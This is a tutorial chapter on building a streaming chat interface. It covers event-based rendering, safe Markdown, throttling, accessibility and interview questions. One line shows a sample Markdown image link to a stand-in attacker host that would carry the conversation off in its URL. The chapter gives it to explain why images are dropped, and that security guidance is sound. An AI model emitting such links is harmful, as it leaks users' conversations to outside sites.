# 10. Building a streaming chat UI

## The idea in plain words

- **Streaming UI**: show the answer while it is being written. The total time is the same, but
  the visitor waits half a second for the first words, not several seconds for all of them.
- **An answer is a list of events, not a string**: text pieces, "ignore what I said before",
  and a final check result. The UI works out what to show from that list.
- **Model output is untrusted input.** Treat it like a comment posted by a stranger.

**Analogy:** a live captioner. They type while the speaker talks, sometimes strike out a line
and retype it, and add a note at the end. The viewer should see only the current version.

```mermaid
flowchart LR
    S["/api/chat stream"] --> U[useChat<br/>message.parts]
    U --> V["describeAnswer()<br/>pure function"]
    V -->|text after last revision| M[Markdown<br/>no HTML, no images]
    V -->|caveat| N[notice]
    V -->|refusal| C[contact card]
```

## Why we did it this way

- **Deriving, not storing.** `describeAnswer()` computes the view from the events each time, so
  the screen cannot disagree with the stream. In .NET terms: a computed view-model property,
  not a second field to keep in sync. It is also easy to test without a browser.
- **No HTML and no images.** `react-markdown` builds React elements and never sets
  `innerHTML`. Images are dropped because a browser loads them without a click:
  `![](https://evil.example/?q=...)` could send the conversation to another site.
- **Re-render less.** Updates are limited to one per 50 ms, and finished answers are memoised,
  so a new word does not re-parse the whole conversation.
- **Read-only instead of disabled.** A disabled field loses keyboard focus, so a keyboard user
  would have to find the input again after every answer.
- **Quiet for screen readers.** Only "Answering" and "Answer ready" are announced. Announcing
  every word would be unusable.
- **An unfinished answer says so.** If the visitor presses Stop, the check result never
  arrives, and the UI says the facts were not checked.
- **Look at the real page.** All tests passed while the site was using Times New Roman, because
  a CSS variable pointed to itself. Only a screenshot showed it.

## Interview questions

1. **How do you render streamed Markdown safely?** Parse it into elements with raw HTML off,
   allow only safe URL schemes, drop images, and re-parse only the message that changed.
2. **What happens when the stream fails halfway?** The status is already 200, so the error
   arrives as an event. Keep the partial text, mark it as incomplete, and offer a retry that
   replaces it. Never show raw error text, because it can contain internals.
3. **Why `useChat` and not your own `fetch` loop?** It already handles the stream format,
   cancelling and state. The cost is a dependency tied to the SDK version, so our own rules stay
   in plain functions that do not depend on it.
